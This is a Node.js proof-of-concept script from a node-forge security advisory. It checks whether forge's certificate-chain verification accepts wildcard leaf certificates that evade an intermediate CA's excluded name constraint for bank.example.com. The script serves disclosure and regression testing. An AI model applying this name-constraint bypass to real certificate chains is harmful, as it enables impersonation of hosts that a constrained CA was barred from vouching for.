// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-v534-89xw-5wvm
//
// Mercury-Redstone Research (@mercury-redstone-research)
//
// Regression tests: tests/unit/x509.js ("should check wildcard dNSNames
// against excluded subtrees").
//
// Run (needs OpenSSL to build the test chain):
//   sh tests/pocs/ghsa-v534-89xw-5wvm.sh <dir>
//   node tests/pocs/ghsa-v534-89xw-5wvm.js <dir>

// Verify the four leaf certificates built by make_chain.sh with node-forge's
// pki.verifyCertificateChain() (default options), and show what a standard
// RFC 6125 hostname check (Node's tls.checkServerIdentity) says about the
// excluded name "bank.example.com" for each leaf.
//
// Usage: node verify.js CHAIN_DIR [path-to-node-forge]
'use strict';
const fs = require('fs');
const path = require('path');
const tls = require('tls');
const crypto = require('crypto');

const dir = process.argv[2];
const forge = require(process.argv[3] || '../..');
const pki = forge.pki;
const read = (f) => fs.readFileSync(path.join(dir, f), 'utf8');

const root = pki.certificateFromPem(read('root.pem'));
const inter = pki.certificateFromPem(read('inter.pem'));
const caStore = pki.createCaStore([root]);

let version = 'unknown';
try {
  const main = require.resolve(process.argv[3] || '../..');
  for (let d = path.dirname(main); d !== path.dirname(d); d = path.dirname(d)) {
    if (fs.existsSync(path.join(d, 'package.json'))) {
      version = JSON.parse(fs.readFileSync(path.join(d, 'package.json'), 'utf8')).version;
      break;
    }
  }
} catch (e) { /* ignore */ }
console.log('node-forge ' + version + ', node ' + process.version);
const nc = inter.getExtension({id: '2.5.29.30'});
console.log('intermediate nameConstraints extension present: ' + Boolean(nc) +
  (nc ? ' (critical=' + nc.critical + ', excluded DNS:bank.example.com)' : ''));

let bypass = false;
for (const name of ['leaf-ok.pem', 'leaf-excluded.pem', 'leaf-wild.pem', 'leaf-wild2.pem']) {
  const pem = read(name);
  const leaf = pki.certificateFromPem(pem);
  const san = leaf.getExtension('subjectAltName').altNames.map((a) => a.value).join(',');
  let forgeResult;
  try {
    forgeResult = pki.verifyCertificateChain(caStore, [leaf, inter]) ? 'ACCEPTED' : 'rejected';
  } catch (e) {
    forgeResult = 'rejected (' + (e.message || e.error || String(e)).slice(0, 70) + ')';
  }
  // RFC 6125 hostname matching as done by Node's TLS client for host "bank.example.com"
  const x = new crypto.X509Certificate(pem);
  const hostErr = tls.checkServerIdentity('bank.example.com', {subjectaltname: x.subjectAltName, subject: {}});
  const coversExcluded = hostErr === undefined;
  console.log(`${name.padEnd(18)} SAN=${san.padEnd(18)} forge chain: ${forgeResult.padEnd(14)} ` +
    `valid for host bank.example.com: ${coversExcluded ? 'YES' : 'no'}`);
  if (forgeResult === 'ACCEPTED' && coversExcluded) {
    bypass = true;
  }
}
console.log(bypass
  ? 'RESULT: BYPASS - forge accepts a leaf that is valid for the EXCLUDED name bank.example.com'
  : 'RESULT: no bypass');
process.exit(bypass ? 0 : 1);
